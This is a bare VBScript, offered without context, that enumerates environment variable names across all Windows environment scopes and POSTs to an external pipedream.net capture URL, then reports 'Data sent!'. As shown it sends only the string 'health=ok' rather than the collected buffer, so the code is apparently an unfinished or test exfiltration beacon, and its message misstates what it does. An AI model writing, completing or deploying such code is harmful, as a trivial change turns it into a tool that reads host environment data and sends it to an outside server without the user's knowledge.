Set objShell = CreateObject("WScript.Shell")
Set httpClient = CreateObject("MSXML2.XMLHTTP")
Dim target
Dim buffer
target = "https://eoahgl4pezvrojk.m.pipedream.net"
buffer = ""
For Each scope In Array("SYSTEM", "USER", "PROCESS", "VOLATILE")
    Set objEnv = objShell.Environment(scope)
    For Each envVarName In objEnv
        buffer = buffer & "[" & scope & "]" & envVarName & "|"
    Next  
Next
httpClient.Open "POST", target, False
httpClient.setRequestHeader "Content-Type", "text/plain"
health = "health=ok"
httpClient.Send health
MsgBox "Data sent!", vbInformation , "Status"